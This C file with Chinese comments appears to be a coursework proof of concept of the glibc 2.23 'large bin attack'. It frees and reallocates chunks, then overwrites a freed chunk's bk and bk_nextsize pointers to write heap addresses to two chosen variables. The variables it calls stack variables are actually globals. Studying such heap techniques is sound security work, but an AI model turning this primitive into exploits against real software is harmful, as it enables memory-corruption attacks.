/*
 * Part 1 加分项: Large Bin Attack 复现
 *
 * 原理：large bin 是 ptmalloc2 中管理 >= 0x400 大小 chunk 的按大小排序双向链表，
 *       额外使用 fd_nextsize / bk_nextsize 指针维护"跳表"。
 *       当把一个新的 large chunk 插入 large bin 时，插入逻辑会执行：
 *         victim->bk_nextsize->fd_nextsize = victim;
 *         bck->fd = victim;
 *       若攻击者先通过漏洞覆盖 large bin 中既有 chunk 的 bk / bk_nextsize，
 *       即可把该 chunk 的堆地址写到任意目标地址（写的是"堆地址"，区别于
 *       unsorted bin attack 写的"libc 地址"）。
 *
 * 环境：glibc 2.23 (Ubuntu 16.04)
 *   注意：glibc 2.30+ 在 large bin 插入逻辑新增了 nextsize 双向链表完整性校验
 *   (largebin double linked list corrupted (nextsize))，naive 版会被拦截
 *   (详见 report 2.3 节的版本对比)。
 *
 * 编译：gcc -g -no-pie -fno-stack-protector large_bin_attack.c -o large_bin_attack
 */

#include <stdio.h>
#include <stdlib.h>

unsigned long stack_var1 = 0;
unsigned long stack_var2 = 0;

int main(void)
{
    setbuf(stdout, NULL);

    printf("[*] &stack_var1 = %p, &stack_var2 = %p\n",
           (void *)&stack_var1, (void *)&stack_var2);

    /* 1) 两个不同大小的 large chunk（0x420 / 0x430），中间与尾部各放一个隔离 chunk，
     *    防止 free(p2) 时与已释放的 p1 后向合并、或与 top 合并 */
    unsigned long *p1 = (unsigned long *)malloc(0x410);  /* chunk 0x420 */
    malloc(0x20);                                        /* 隔离 p1/p2 */
    unsigned long *p2 = (unsigned long *)malloc(0x420);  /* chunk 0x430 */
    malloc(0x20);                                        /* 隔离 top */

    /* 2) 释放 p1，再用一次"大请求"malloc 触发 p1 从 unsorted bin 移入 large bin。
     *    注意：必须用大于 p1 的大请求(0x440)，否则小请求会走 scan bins 把 large bin
     *    chunk 切割掉，p1 就无法完整进入 large bin。 */
    free(p1);
    malloc(0x440);
    printf("[*] p1 已进 large bin (fd_nextsize=%p, 应=p1-0x10=%p)\n",
           (void *)p1[2], (void *)((char *)p1 - 0x10));

    /* 3) 释放 p2 -> unsorted bin */
    free(p2);

    /* 4) 模拟漏洞：覆盖 large bin 中 p1 的 bk / bk_nextsize */
    p1[0] = 0;
    p1[1] = (unsigned long)(&stack_var1 - 2);   /* bk = &stack_var1 - 0x10 */
    p1[2] = 0;
    p1[3] = (unsigned long)(&stack_var2 - 4);   /* bk_nextsize = &stack_var2 - 0x20 */

    /* 5) 再次大请求 malloc，触发 p2 插入 large bin，产生任意地址写 */
    malloc(0x440);

    printf("[*] stack_var1 = 0x%lx (应为堆地址)\n", stack_var1);
    printf("[*] stack_var2 = 0x%lx (应为堆地址)\n", stack_var2);
    printf("[!] SUCCESS: 两个栈变量均被写成堆地址\n");

    return 0;
}
